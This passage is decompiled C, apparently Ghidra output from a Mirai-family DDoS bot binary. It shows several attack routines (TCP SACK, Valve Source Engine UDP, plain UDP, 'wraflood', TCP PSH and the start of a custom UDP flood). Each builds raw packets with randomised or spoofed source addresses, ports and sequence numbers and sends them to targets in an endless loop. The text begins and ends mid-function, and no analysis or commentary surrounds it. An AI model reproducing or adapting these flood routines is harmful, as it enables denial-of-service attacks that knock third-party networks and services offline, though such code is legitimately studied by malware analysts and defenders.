    connect(__fd,param_2,0x10);
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  return;
}

// ---- attack_tcpsack @ 00402ef8 ----

int attack_tcpsack(ulong param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  uint uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  undefined2 uVar14;
  uint uVar15;
  int iVar16;
  int iVar17;
  int __fd;
  int iVar18;
  uint uVar19;
  undefined4 uVar20;
  uint uVar21;
  void *pvVar22;
  long lVar23;
  undefined1 *puVar24;
  sockaddr *__addr;
  void *__buf;
  int local_4;
  
  uVar1 = (uint)param_1 & 0xff;
  pvVar22 = calloc(param_1 & 0xff,8);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar5 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,1);
  uVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar15 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x12,0);
  uVar8 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xc,0);
  uVar10 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar12 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar13 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar17 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_0049fd30);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_4 = 1;
    iVar18 = setsockopt(__fd,0,3,&local_4,4);
    if (iVar18 != -1) {
      for (local_4 = 0; local_4 < (int)uVar1; local_4 = local_4 + 1) {
        rand();
        iVar18 = local_4;
        puVar24 = (undefined1 *)calloc(0xffff,1);
        puVar24[8] = uVar3;
        *(undefined1 **)((long)pvVar22 + (long)iVar18 * 8) = puVar24;
        *puVar24 = 0x45;
        puVar24[1] = uVar2;
        *(undefined2 *)(puVar24 + 2) = 0x3c00;
        *(ushort *)(puVar24 + 4) = uVar5 >> 8 | uVar5 << 8;
        if (cVar4 != '\0') {
          *(undefined2 *)(puVar24 + 6) = 0x40;
        }
        puVar24[9] = 6;
        uVar20 = *(undefined4 *)(param_2 + (long)iVar18 * 0x18 + 0x10);
        *(int *)(puVar24 + 0xc) = iVar17;
        *(undefined4 *)(puVar24 + 0x10) = uVar20;
        *(ushort *)(puVar24 + 0x14) = uVar6 >> 8 | uVar6 << 8;
        *(ushort *)(puVar24 + 0x16) = uVar7 >> 8 | uVar7 << 8;
        *(uint *)(puVar24 + 0x18) = uVar15 >> 8 & 0xff | (uVar15 & 0xff) << 8;
        *(ushort *)(puVar24 + 0x20) =
             (uVar13 & 1) << 8 | 0xa0 | (uVar12 & 1) << 9 | (uVar11 & 1) << 10 | (uVar10 & 1) << 0xb
             | (uVar9 & 1) << 0xc | (uVar8 & 1) << 0xd | *(ushort *)(puVar24 + 0x20) & 0xc00f;
        *(undefined2 *)(puVar24 + 0x28) = 0x402;
        uVar21 = rand_next();
        uVar21 = (uVar21 & 0xf) + 0x578;
        *(ushort *)(puVar24 + 0x2a) = (ushort)(uVar21 >> 8) | (ushort)((uVar21 & 0xff00ff) << 8);
        *(undefined4 *)(puVar24 + 0x2c) = 0xa080204;
        uVar20 = rand_next();
        *(undefined4 *)(puVar24 + 0x30) = uVar20;
        *(undefined8 *)(puVar24 + 0x34) = 0x603030100000000;
      }
      do {
        for (local_4 = 0; local_4 < (int)uVar1; local_4 = local_4 + 1) {
          __buf = *(void **)((long)pvVar22 + (long)local_4 * 8);
          lVar23 = param_2 + (long)local_4 * 0x18;
          if (*(byte *)(lVar23 + 0x14) < 0x20) {
            uVar21 = *(uint *)(lVar23 + 0x10);
            uVar21 = (uVar21 & 0xff00ff00) >> 8 | (uVar21 & 0xff00ff) << 8;
            uVar19 = rand_next();
            uVar21 = (uVar19 >> (ulong)(*(byte *)(param_2 + (long)local_4 * 0x18 + 0x14) & 0x1f)) +
                     (uVar21 >> 0x10 | uVar21 << 0x10);
            uVar21 = (uVar21 & 0xff00ff00) >> 8 | (uVar21 & 0xff00ff) << 8;
            *(uint *)((long)__buf + 0x10) = uVar21 >> 0x10 | uVar21 << 0x10;
          }
          if (iVar17 == -1) {
            uVar20 = rand_next();
            *(undefined4 *)((long)__buf + 0xc) = uVar20;
          }
          if (uVar5 == 0xffff) {
            uVar14 = rand_next();
            *(undefined2 *)((long)__buf + 4) = uVar14;
          }
          if (uVar6 == 0xffff) {
            uVar14 = rand_next();
            *(undefined2 *)((long)__buf + 0x14) = uVar14;
          }
          if (uVar7 == 0xffff) {
            uVar14 = rand_next();
            *(undefined2 *)((long)__buf + 0x16) = uVar14;
          }
          if (uVar15 == 0xffff) {
            uVar20 = rand_next();
            *(undefined4 *)((long)__buf + 0x18) = uVar20;
          }
          if (iVar16 == 0xffff) {
            uVar20 = rand_next();
            *(undefined4 *)((long)__buf + 0x1c) = uVar20;
          }
          if ((uVar8 & 0xff) != 0) {
            uVar14 = rand_next();
            *(undefined2 *)((long)__buf + 0x26) = uVar14;
          }
          *(undefined2 *)((long)__buf + 10) = 0;
          uVar14 = checksum_generic(__buf,0x14);
          *(undefined2 *)((long)__buf + 10) = uVar14;
          *(undefined2 *)((long)__buf + 0x24) = 0;
          uVar14 = checksum_tcpudp(__buf,(long)__buf + 0x14,0x2800,0x28);
          *(undefined2 *)((long)__buf + 0x24) = uVar14;
          __addr = (sockaddr *)(param_2 + (long)local_4 * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((long)__buf + 0x16);
          sendto(__fd,__buf,0x3c,0x4000,__addr,0x10);
        }
      } while( true );
    }
    __fd = close(__fd);
  }
  return __fd;
}

// ---- attack_udp_vse @ 004033b8 ----

int attack_udp_vse(ulong param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  uint uVar1;
  uint uVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  undefined *puVar5;
  undefined1 uVar6;
  undefined1 uVar7;
  char cVar8;
  ushort uVar9;
  ushort uVar10;
  undefined2 uVar11;
  uint uVar12;
  int __fd;
  int iVar13;
  uint uVar14;
  void *pvVar15;
  undefined8 uVar16;
  long lVar17;
  undefined1 *puVar18;
  sockaddr *__addr;
  void *__buf;
  int local_8;
  uint local_4;
  
  uVar1 = (uint)param_1 & 0xff;
  pvVar15 = calloc(param_1 & 0xff,8);
  uVar6 = attack_get_opt_int(param_3,param_4,2,0);
  uVar12 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar8 = attack_get_opt_int(param_3,param_4,5,0);
  uVar9 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar10 = attack_get_opt_int(param_3,param_4,7,0x6987);
  table_unlock_val(2);
  uVar16 = table_retrieve_val(2,&local_4);
  __fd = socket(2,3,0x11);
  if (__fd != -1) {
    local_8 = 1;
    iVar13 = setsockopt(__fd,0,3,&local_8,4);
    puVar5 = PTR_LOCAL_ADDR_0049fd30;
    if (iVar13 != -1) {
      iVar13 = 0;
      while (iVar13 < (int)uVar1) {
        local_8 = iVar13;
        puVar18 = (undefined1 *)calloc(0x80,1);
        puVar18[1] = uVar6;
        uVar2 = (local_4 & 0xffff) + 0x20;
        *puVar18 = 0x45;
        *(ushort *)(puVar18 + 2) = (ushort)(uVar2 >> 8) & 0xff | (ushort)((uVar2 & 0xff00ff) << 8);
        *(undefined1 **)((long)pvVar15 + (long)iVar13 * 8) = puVar18;
        *(ushort *)(puVar18 + 4) = (ushort)(uVar12 >> 8) & 0xff | (ushort)((uVar12 & 0xff00ff) << 8)
        ;
        puVar18[8] = uVar7;
        if (cVar8 != '\0') {
          *(undefined2 *)(puVar18 + 6) = 0x40;
        }
        uVar2 = (local_4 & 0xffff) + 0xc;
        puVar18[9] = 0x11;
        uVar3 = *(undefined4 *)puVar5;
        *(ushort *)(puVar18 + 0x18) =
             (ushort)(uVar2 >> 8) & 0xff | (ushort)((uVar2 & 0xff00ff) << 8);
        *(undefined4 *)(puVar18 + 0x1c) = 0xffffffff;
        uVar4 = *(undefined4 *)(param_2 + (long)iVar13 * 0x18 + 0x10);
        *(undefined4 *)(puVar18 + 0xc) = uVar3;
        *(undefined4 *)(puVar18 + 0x10) = uVar4;
        *(ushort *)(puVar18 + 0x14) = uVar9 >> 8 | uVar9 << 8;
        *(ushort *)(puVar18 + 0x16) = uVar10 >> 8 | uVar10 << 8;
        util_memcpy(puVar18 + 0x20,uVar16);
        iVar13 = local_8 + 1;
      }
      do {
        for (local_8 = 0; local_8 < (int)uVar1; local_8 = local_8 + 1) {
          __buf = *(void **)((long)pvVar15 + (long)local_8 * 8);
          lVar17 = param_2 + (long)local_8 * 0x18;
          if (*(byte *)(lVar17 + 0x14) < 0x20) {
            uVar2 = *(uint *)(lVar17 + 0x10);
            uVar2 = (uVar2 & 0xff00ff00) >> 8 | (uVar2 & 0xff00ff) << 8;
            uVar14 = rand_next();
            uVar2 = (uVar14 >> (ulong)(*(byte *)(param_2 + (long)local_8 * 0x18 + 0x14) & 0x1f)) +
                    (uVar2 >> 0x10 | uVar2 << 0x10);
            uVar2 = (uVar2 & 0xff00ff00) >> 8 | (uVar2 & 0xff00ff) << 8;
            *(uint *)((long)__buf + 0x10) = uVar2 >> 0x10 | uVar2 << 0x10;
          }
          if ((uVar12 & 0xffff) == 0xffff) {
            uVar11 = rand_next();
            *(undefined2 *)((long)__buf + 4) = uVar11;
          }
          if (uVar9 == 0xffff) {
            uVar11 = rand_next();
            *(undefined2 *)((long)__buf + 0x14) = uVar11;
          }
          if (uVar10 == 0xffff) {
            uVar11 = rand_next();
            *(undefined2 *)((long)__buf + 0x16) = uVar11;
          }
          *(undefined2 *)((long)__buf + 10) = 0;
          uVar11 = checksum_generic(__buf,0x14);
          *(undefined2 *)((long)__buf + 10) = uVar11;
          *(undefined2 *)((long)__buf + 0x1a) = 0;
          uVar11 = checksum_tcpudp(__buf,(long)__buf + 0x14,*(undefined2 *)((long)__buf + 0x18),
                                   local_4 + 0xc);
          *(undefined2 *)((long)__buf + 0x1a) = uVar11;
          __addr = (sockaddr *)(param_2 + (long)local_8 * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((long)__buf + 0x16);
          sendto(__fd,__buf,(long)(int)local_4 + 0x20,0x4000,__addr,0x10);
        }
      } while( true );
    }
    __fd = close(__fd);
  }
  return __fd;
}

// ---- attack_udp_plain @ 004036e4 ----

void attack_udp_plain(ulong param_1,sockaddr *param_2,undefined1 param_3,undefined8 param_4)

{
  uint uVar1;
  uint uVar2;
  int *piVar3;
  undefined8 *puVar4;
  char cVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  int __fd;
  uint uVar10;
  undefined8 *puVar11;
  int *piVar12;
  int *piVar13;
  undefined8 *puVar14;
  long lVar15;
  void *pvVar16;
  sockaddr local_10;
  
  uVar1 = (uint)param_1 & 0xff;
  puVar11 = (undefined8 *)calloc(param_1 & 0xff,8);
  piVar12 = (int *)calloc(param_1 & 0xff,4);
  uVar6 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar8 = attack_get_opt_int(param_3,param_4,0,0x1000);
  cVar5 = attack_get_opt_int(param_3,param_4,1);
  local_10.sa_family = 0;
  local_10.sa_data[0] = '\0';
  local_10.sa_data[1] = '\0';
  local_10.sa_data[2] = '\0';
  local_10.sa_data[3] = '\0';
  local_10.sa_data[4] = '\0';
  local_10.sa_data[5] = '\0';
  local_10.sa_data[6] = '\0';
  local_10.sa_data[7] = '\0';
  local_10.sa_data[8] = '\0';
  local_10.sa_data[9] = '\0';
  local_10.sa_data[10] = '\0';
  local_10.sa_data[0xb] = '\0';
  local_10.sa_data[0xc] = '\0';
  local_10.sa_data[0xd] = '\0';
  if (uVar7 == 0xffff) {
    uVar7 = rand_next();
  }
  else {
    uVar7 = uVar7 >> 8 | uVar7 << 8;
  }
  lVar15 = 0;
  while( true ) {
    if ((int)uVar1 <= (int)lVar15) {
      piVar3 = piVar12;
      puVar4 = puVar11;
      do {
        do {
          puVar14 = puVar4;
          piVar13 = piVar3;
          piVar3 = piVar12;
          puVar4 = puVar11;
        } while (piVar13 == piVar12 + uVar1);
        pvVar16 = (void *)*puVar14;
        if (cVar5 != '\0') {
          rand_str(pvVar16,uVar8);
        }
        send(*piVar13,pvVar16,(ulong)uVar8,0x4000);
        piVar3 = piVar13 + 1;
        puVar4 = puVar14 + 1;
      } while( true );
    }
    pvVar16 = calloc(0xffff,1);
    puVar11[lVar15] = pvVar16;
    uVar9 = uVar6 >> 8 | uVar6 << 8;
    if (uVar6 == 0xffff) {
      uVar9 = rand_next();
    }
    *(ushort *)param_2->sa_data = uVar9;
    __fd = socket(2,2,0x11);
    piVar12[lVar15] = __fd;
    if (__fd == -1) break;
    local_10.sa_data._0_2_ = uVar7;
    local_10.sa_family = 2;
    local_10.sa_data._2_4_ = 0;
    bind(__fd,&local_10,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar2._0_2_ = param_2[1].sa_family;
      uVar2._2_1_ = param_2[1].sa_data[0];
      uVar2._3_1_ = param_2[1].sa_data[1];
      uVar2 = (uVar2 & 0xff00ff00) >> 8 | (uVar2 & 0xff00ff) << 8;
      uVar10 = rand_next();
      uVar2 = (uVar10 >> (ulong)((byte)param_2[1].sa_data[2] & 0x1f)) +
              (uVar2 >> 0x10 | uVar2 << 0x10);
      uVar2 = (uVar2 & 0xff00ff00) >> 8 | (uVar2 & 0xff00ff) << 8;
      *(uint *)(param_2->sa_data + 2) = uVar2 >> 0x10 | uVar2 << 0x10;
    }
    lVar15 = lVar15 + 1;
    connect(__fd,param_2,0x10);
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  return;
}

// ---- attack_wraflood @ 004038f4 ----
int attack_wraflood(uint param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  undefined1 uVar1;
  char cVar2;
  byte bVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  undefined2 uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int iVar16;
  int __fd;
  int iVar17;
  uint uVar18;
  uint uVar19;
  uint uVar20;
  undefined4 uVar21;
  void *pvVar22;
  long lVar23;
  undefined1 *puVar24;
  sockaddr *__addr;
  void *__buf;
  int local_7c;
  undefined8 local_78;
  undefined4 uStack_70;
  char cStack_6c;
  char cStack_6b;
  char cStack_6a;
  char cStack_69;
  undefined1 local_68;
  undefined8 uStack_67;
  undefined8 local_58;
  undefined8 uStack_50;
  undefined8 uStack_48;
  undefined8 uStack_40;
  undefined4 local_38;
  undefined8 local_30;
  undefined8 uStack_28;
  undefined8 uStack_20;
  undefined4 uStack_18;
  undefined4 local_14;
  undefined4 uStack_10;
  undefined8 uStack_c;
  
  param_1 = param_1 & 0xff;
  rand_init();
  pvVar22 = calloc((ulong)param_1,8);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar9 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar13 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar2 = attack_get_opt_int(param_3,param_4,5,0);
  uVar10 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar11 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar14 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0x12,0);
  bVar3 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar4 = attack_get_opt_int(param_3,param_4,0xc,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar6 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xf,1);
  bVar8 = attack_get_opt_int(param_3,param_4,0x10,0);
  attack_get_opt_int(param_3,param_4,1,0);
  iVar16 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_0049fd30);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_7c = 1;
    iVar17 = setsockopt(__fd,0,3,&local_7c,4);
    if (iVar17 != -1) {
      uVar13 = uVar13 & 0xff;
      iVar17 = 0;
      while (iVar17 < (int)param_1) {
        local_7c = iVar17;
        puVar24 = (undefined1 *)calloc(0x5e6,1);
        *(undefined1 **)((long)pvVar22 + (long)iVar17 * 8) = puVar24;
        *puVar24 = 0x45;
        puVar24[1] = uVar1;
        *(undefined2 *)(puVar24 + 2) = 0x4000;
        *(ushort *)(puVar24 + 4) = uVar9 >> 8 | uVar9 << 8;
        *(undefined2 *)(puVar24 + 6) = 0x40;
        if (uVar13 == 0) {
          uVar13 = rand_next();
          uVar13 = uVar13 % 0x1f + 100;
        }
        puVar24[8] = (char)uVar13;
        if (cVar2 != '\0') {
          *(undefined2 *)(puVar24 + 6) = 0x40;
        }
        puVar24[9] = 6;
        uVar21 = *(undefined4 *)(param_2 + (long)local_7c * 0x18 + 0x10);
        *(int *)(puVar24 + 0xc) = iVar16;
        *(undefined4 *)(puVar24 + 0x10) = uVar21;
        *(ushort *)(puVar24 + 0x14) = uVar10 >> 8 | uVar10 << 8;
        *(ushort *)(puVar24 + 0x16) = uVar11 >> 8 | uVar11 << 8;
        *(uint *)(puVar24 + 0x18) = uVar14 >> 8 & 0xff | (uVar14 & 0xff) << 8;
        puVar24[0x21] =
             bVar8 & 1 | (bVar7 & 1) << 1 | (bVar6 & 1) << 2 | (bVar5 & 1) << 3 | (bVar4 & 1) << 4 |
             (bVar3 & 1) << 5 | puVar24[0x21] & 0xc0;
        uStack_28 = _UNK_00462ee4;
        local_30 = _DAT_00462edc;
        uStack_18 = _UNK_00462ef4;
        uStack_20 = _DAT_00462eec;
        local_14 = _DAT_00462ef8;
        uStack_10 = _UNK_00462efc;
        uStack_c = _UNK_00462f00;
        cStack_6c = (char)((uint7)_DAT_00462f11 >> 0x18);
        cStack_6b = (char)((uint7)_DAT_00462f11 >> 0x20);
        cStack_6a = (char)((uint7)_DAT_00462f11 >> 0x28);
        cStack_69 = (char)((uint7)_DAT_00462f11 >> 0x30);
        local_78 = _DAT_00462f08;
        uStack_70 = CONCAT31((int3)_DAT_00462f11,UNK_00462f10);
        local_68 = UNK_00462f18;
        uStack_67 = _UNK_00462f19;
        local_58 = _DAT_00462f24;
        uStack_50 = _UNK_00462f2c;
        uStack_40 = _UNK_00462f3c;
        uStack_48 = _DAT_00462f34;
        local_38 = DAT_00462f44;
        uVar18 = rand_next();
        local_78._0_4_ =
             CONCAT13((char)*(undefined4 *)((long)&local_58 + (ulong)(uVar18 % 9) * 4),
                      (undefined3)local_78);
        uVar18 = rand_next();
        local_78 = CONCAT17((char)uVar18 + (char)(uVar18 / 6) * -6 + '\x06',(undefined7)local_78);
        uVar18 = rand_next();
        cStack_6c = (char)uVar18 + (char)(uVar18 / 0xfa) * '\x06' + '\x01';
        uVar18 = rand_next();
        cStack_6b = (char)uVar18 + (char)(uVar18 / 0xfa) * '\x06' + '\x01';
        uVar18 = rand_next();
        cStack_6a = (char)uVar18 + (char)(uVar18 / 0xfa) * '\x06' + '\x01';
        uVar18 = rand_next();
        cStack_69 = (char)uVar18 + (char)(uVar18 / 0xfa) * '\x06' + '\x01';
        uVar18 = rand_next();
        uVar18 = *(uint *)((long)&local_30 + (ulong)(uVar18 % 0xb) * 4);
        *(ushort *)(puVar24 + 0x22) =
             (ushort)(uVar18 >> 8) & 0xff | (ushort)((uVar18 & 0xff00ff) << 8);
        *(undefined8 *)(puVar24 + 0x28) = local_78;
        *(ulong *)(puVar24 + 0x30) =
             CONCAT17(cStack_69,
                      CONCAT16(cStack_6a,CONCAT15(cStack_6b,CONCAT14(cStack_6c,uStack_70))));
        *(ulong *)(puVar24 + 0x38) = CONCAT81(uStack_67,local_68);
        *(ushort *)(puVar24 + 0x20) =
             *(ushort *)(puVar24 + 0x20) & 0xff00 | *(ushort *)(puVar24 + 0x20) & 0xf | 0xb0;
        iVar17 = local_7c + 1;
      }
      do {
        for (local_7c = 0; local_7c < (int)param_1; local_7c = local_7c + 1) {
          __buf = *(void **)((long)pvVar22 + (long)local_7c * 8);
          lVar23 = param_2 + (long)local_7c * 0x18;
          if (*(byte *)(lVar23 + 0x14) < 0x20) {
            uVar13 = *(uint *)(lVar23 + 0x10);
            uVar13 = (uVar13 & 0xff00ff00) >> 8 | (uVar13 & 0xff00ff) << 8;
            uVar18 = rand_next();
            uVar13 = (uVar18 >> (ulong)(*(byte *)(param_2 + (long)local_7c * 0x18 + 0x14) & 0x1f)) +
                     (uVar13 >> 0x10 | uVar13 << 0x10);
            uVar13 = (uVar13 & 0xff00ff00) >> 8 | (uVar13 & 0xff00ff) << 8;
            *(uint *)((long)__buf + 0x10) = uVar13 >> 0x10 | uVar13 << 0x10;
          }
          if (iVar16 == -1) {
            uVar13 = rand_next();
            uVar18 = rand_next();
            uVar19 = rand_next();
            uVar20 = rand_next();
            *(uint *)((long)__buf + 0xc) =
                 uVar19 & 0xff00 | uVar20 & 0xff | uVar13 & 0xff000000 | uVar18 & 0xff0000;
          }
          if (uVar9 == 0xffff) {
            uVar12 = rand_next();
            *(undefined2 *)((long)__buf + 4) = uVar12;
          }
          if (uVar10 == 0xffff) {
            uVar12 = rand_next();
            *(undefined2 *)((long)__buf + 0x14) = uVar12;
          }
          if (uVar11 == 0xffff) {
            uVar12 = rand_next();
            *(undefined2 *)((long)__buf + 0x16) = uVar12;
          }
          if (uVar14 == 0xffff) {
            uVar21 = rand_next();
            *(undefined4 *)((long)__buf + 0x18) = uVar21;
          }
          if (iVar15 == 0xffff) {
            uVar21 = rand_next();
            *(undefined4 *)((long)__buf + 0x1c) = uVar21;
          }
          *(undefined2 *)((long)__buf + 10) = 0;
          uVar12 = checksum_generic(__buf,0x14);
          *(undefined2 *)((long)__buf + 10) = uVar12;
          *(undefined2 *)((long)__buf + 0x24) = 0;
          uVar12 = checksum_tcpudp(__buf,(long)__buf + 0x14,0x2c00,0x2c);
          *(undefined2 *)((long)__buf + 0x24) = uVar12;
          __addr = (sockaddr *)(param_2 + (long)local_7c * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((long)__buf + 0x16);
          sendto(__fd,__buf,0x40,0x4000,__addr,0x10);
        }
      } while( true );
    }
    __fd = close(__fd);
  }
  return __fd;
}

// ---- attack_tcppsh @ 00403ef0 ----

int attack_tcppsh(ulong param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  uint uVar1;
  uint uVar2;
  undefined1 uVar3;
  undefined1 uVar4;
  char cVar5;
  char cVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  ushort uVar14;
  ushort uVar15;
  undefined2 uVar16;
  uint uVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  int __fd;
  int iVar21;
  uint uVar22;
  undefined4 uVar23;
  void *pvVar24;
  long lVar25;
  undefined1 *puVar26;
  sockaddr *__addr;
  void *__buf;
  ushort local_38;
  int local_4;
  
  uVar1 = (uint)param_1 & 0xff;
  pvVar24 = calloc(param_1 & 0xff,8);
  uVar3 = attack_get_opt_int(param_3,param_4,2,0);
  uVar7 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar5 = attack_get_opt_int(param_3,param_4,5,0);
  uVar8 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar9 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar17 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar18 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  uVar10 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar12 = attack_get_opt_int(param_3,param_4,0xd,1);
  uVar13 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar14 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar15 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar19 = attack_get_opt_int(param_3,param_4,0,0x5b2);
  cVar6 = attack_get_opt_int(param_3,param_4,1);
  iVar20 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_0049fd30);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_4 = 1;
    iVar21 = setsockopt(__fd,0,3,&local_4,4);
    if (iVar21 != -1) {
      iVar21 = 0;
      while (iVar21 < (int)uVar1) {
        local_4 = iVar21;
        puVar26 = (undefined1 *)calloc(0x5b2,1);
        puVar26[1] = uVar3;
        puVar26[8] = uVar4;
        *(undefined1 **)((long)pvVar24 + (long)iVar21 * 8) = puVar26;
        *puVar26 = 0x45;
        *(ushort *)(puVar26 + 2) =
             (ushort)(iVar19 + 0x28U >> 8) & 0xff | (ushort)((iVar19 + 0x28U & 0xff00ff) << 8);
        *(ushort *)(puVar26 + 4) = uVar7 >> 8 | uVar7 << 8;
        if (cVar5 != '\0') {
          *(undefined2 *)(puVar26 + 6) = 0x40;
        }
        puVar26[9] = 6;
        uVar23 = *(undefined4 *)(param_2 + (long)iVar21 * 0x18 + 0x10);
        *(int *)(puVar26 + 0xc) = iVar20;
        *(undefined4 *)(puVar26 + 0x10) = uVar23;
        *(ushort *)(puVar26 + 0x14) = uVar8 >> 8 | uVar8 << 8;
        *(ushort *)(puVar26 + 0x16) = uVar9 >> 8 | uVar9 << 8;
        *(uint *)(puVar26 + 0x18) = uVar17 >> 8 & 0xff | (uVar17 & 0xff) << 8;
        *(ushort *)(puVar26 + 0x20) =
             (uVar15 & 1) << 8 | 0xa0 | (uVar14 & 1) << 9 | (uVar13 & 1) << 10 | (uVar12 & 1) << 0xb
             | (uVar11 & 1) << 0xc | (uVar10 & 1) << 0xd | *(ushort *)(puVar26 + 0x20) & 0xc00f;
        iVar21 = rand();
        *(short *)(puVar26 + 0x22) = (short)iVar21 + (short)(iVar21 / 0xffff);
        iVar21 = local_4 + 1;
      }
      local_38 = (ushort)(iVar19 + 0x14);
      do {
        for (local_4 = 0; local_4 < (int)uVar1; local_4 = local_4 + 1) {
          __buf = *(void **)((long)pvVar24 + (long)local_4 * 8);
          lVar25 = param_2 + (long)local_4 * 0x18;
          if (*(byte *)(lVar25 + 0x14) < 0x20) {
            uVar2 = *(uint *)(lVar25 + 0x10);
            uVar2 = (uVar2 & 0xff00ff00) >> 8 | (uVar2 & 0xff00ff) << 8;
            uVar22 = rand_next();
            uVar2 = (uVar22 >> (ulong)(*(byte *)(param_2 + (long)local_4 * 0x18 + 0x14) & 0x1f)) +
                    (uVar2 >> 0x10 | uVar2 << 0x10);
            uVar2 = (uVar2 & 0xff00ff00) >> 8 | (uVar2 & 0xff00ff) << 8;
            *(uint *)((long)__buf + 0x10) = uVar2 >> 0x10 | uVar2 << 0x10;
          }
          if (iVar20 == -1) {
            uVar23 = rand_next();
            *(undefined4 *)((long)__buf + 0xc) = uVar23;
          }
          if (uVar7 == 0xffff) {
            uVar16 = rand_next();
            *(undefined2 *)((long)__buf + 4) = uVar16;
          }
          if (uVar8 == 0xffff) {
            uVar16 = rand_next();
            *(undefined2 *)((long)__buf + 0x14) = uVar16;
          }
          if (uVar9 == 0xffff) {
            uVar16 = rand_next();
            *(undefined2 *)((long)__buf + 0x16) = uVar16;
          }
          if (uVar17 == 0xffff) {
            uVar23 = rand_next();
            *(undefined4 *)((long)__buf + 0x18) = uVar23;
          }
          if (iVar18 == 0xffff) {
            uVar23 = rand_next();
            *(undefined4 *)((long)__buf + 0x1c) = uVar23;
          }
          if (cVar6 != '\0') {
            rand_str((long)__buf + 0x28,iVar19);
          }
          *(undefined2 *)((long)__buf + 10) = 0;
          uVar16 = checksum_generic(__buf,0x14);
          *(undefined2 *)((long)__buf + 10) = uVar16;
          *(undefined2 *)((long)__buf + 0x24) = 0;
          uVar16 = checksum_tcpudp(__buf,(long)__buf + 0x14,local_38 >> 8 | local_38 << 8,
                                   iVar19 + 0x14);
          *(undefined2 *)((long)__buf + 0x24) = uVar16;
          __addr = (sockaddr *)(param_2 + (long)local_4 * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((long)__buf + 0x16);
          sendto(__fd,__buf,(long)iVar19 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
    __fd = close(__fd);
  }
  return __fd;
}

// ---- attack_udp_custom @ 004043d4 ----

void attack_udp_custom(ulong param_1,sockaddr *param_2,undefined1 param_3,undefined8 param_4)

{
  uint uVar1;
  ushort uVar5;
  uint uVar7;
  uint uVar8;
  char cVar2;
  byte bVar3;
  ushort uVar4;
  ushort uVar6;
  uint uVar9;
  uint uVar10;
  int iVar11;
  void *pvVar12;
  void *pvVar13;
  void *__buf;
  ulong uVar14;
  size_t __n;
  long lVar15;
  void *pvVar16;
  sockaddr local_10;
  
  uVar1 = (uint)param_1 & 0xff;
  pvVar12 = calloc(param_1 & 0xff,8);
  pvVar13 = calloc(param_1 & 0xff,4);
  uVar4 = attack_get_opt_int(param_3,param_4,7,0xffff);
